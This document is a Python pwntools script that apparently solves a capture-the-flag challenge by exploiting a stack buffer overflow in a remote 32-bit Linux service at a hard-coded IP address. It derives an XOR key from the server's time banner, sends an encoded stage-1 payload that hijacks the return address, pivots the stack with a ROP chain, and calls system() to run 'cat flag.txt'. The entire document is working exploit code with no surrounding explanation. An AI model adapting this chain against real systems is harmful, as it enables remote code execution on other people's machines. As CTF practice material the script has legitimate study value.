from pwn import *
from datetime import datetime, timezone

HOST = "143.198.163.4"
PORT = 3000

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

READ_PLT  = 0x08049040
SYSTEM_PLT = 0x080490B0
LEAVE_RET = 0x0804935D   # leave ; ret

READ_SIZE = 0xA0

# Stack layout from buffer at ebp-0x40:
# 0..59  => buffer / locals overlap
# 60..63 => saved ebx
# 64..67 => saved ebp
# 68..71 => saved ret
OFFSET_EBX = 60
OFFSET_EBP = 64
OFFSET_RET = 68

# Use writable .dynamic, not .bss
STAGE2_BUF = 0x0804BF80
CMD_ADDR   = STAGE2_BUF + 0x20

def encode_payload(data: bytes, start_key: int) -> bytes:
    buf = bytearray(data)
    key = start_key & 0xffffffff

    for off in range(0, len(buf), 4):
        kb = p32(key)
        n = min(4, len(buf) - off)
        for i in range(n):
            buf[off + i] ^= kb[i]
        key = (key + 1) & 0xffffffff

    return bytes(buf)

def parse_epoch_from_banner(banner: str) -> int:
    for line in banner.splitlines():
        if "Currently the time is:" in line:
            timestr = line.split("Currently the time is: ", 1)[1].strip()
            dt = datetime.strptime(timestr, "%a %b %d %H:%M:%S %Y").replace(tzinfo=timezone.utc)
            return int(dt.timestamp())
    raise ValueError("Could not parse time line")

def build_stage2() -> bytes:
    # After pivot:
    #   leave; ret  => esp = STAGE2_BUF
    #   pop ebp     => consumes first dword
    #   ret         => jumps to next dword
    #
    # Layout at STAGE2_BUF:
    #   [new_ebp]
    #   [system@plt]
    #   [ret after system]
    #   [arg = CMD_ADDR]
    #   [padding...]
    #   ["cat flag.txt; exit\\x00"]
    cmd = b"cat flag.txt; exit\x00"

    stage2  = p32(0x41414141)    # new EBP after pivot
    stage2 += p32(SYSTEM_PLT)
    stage2 += p32(0x42424242)    # dummy return after system
    stage2 += p32(CMD_ADDR)
    stage2  = stage2.ljust(0x20, b"\x00")
    stage2 += cmd
    return stage2

def build_stage1(epoch_key: int, stage2_len: int) -> bytes:
    # read(0, STAGE2_BUF, stage2_len); then return to leave;ret
    #
    # After vulnerable function epilogue:
    #   ebp = overwritten saved ebp = STAGE2_BUF
    #   eip = READ_PLT
    #   stack at esp:
    #       [LEAVE_RET][0][STAGE2_BUF][stage2_len]
    stage1  = b"A" * OFFSET_EBX
    stage1 += p32(0x43434343)      # saved ebx filler
    stage1 += p32(STAGE2_BUF)      # saved ebp
    stage1 += p32(READ_PLT)        # saved ret
    stage1 += p32(LEAVE_RET)       # read() returns here
    stage1 += p32(0)               # fd = stdin
    stage1 += p32(STAGE2_BUF)      # buf
    stage1 += p32(stage2_len)      # count

    stage1 = stage1.ljust(READ_SIZE, b"B")
    return encode_payload(stage1, epoch_key)

def main():
    io = remote(HOST, PORT)

    banner = io.recvuntil(b"2026\n", timeout=5).decode(errors="ignore")
    print(banner, end="")

    epoch_key = parse_epoch_from_banner(banner)

    stage2 = build_stage2()
    stage1 = build_stage1(epoch_key, len(stage2))

    # One send:
    #   first 0xa0 bytes -> vulnerable read()
    #   remaining bytes  -> our ROP read() into STAGE2_BUF
    io.send(stage1 + stage2)

    out = io.recvall(timeout=5).decode(errors="ignore")
    print(out)

    io.close()

if __name__ == "__main__":
    main()
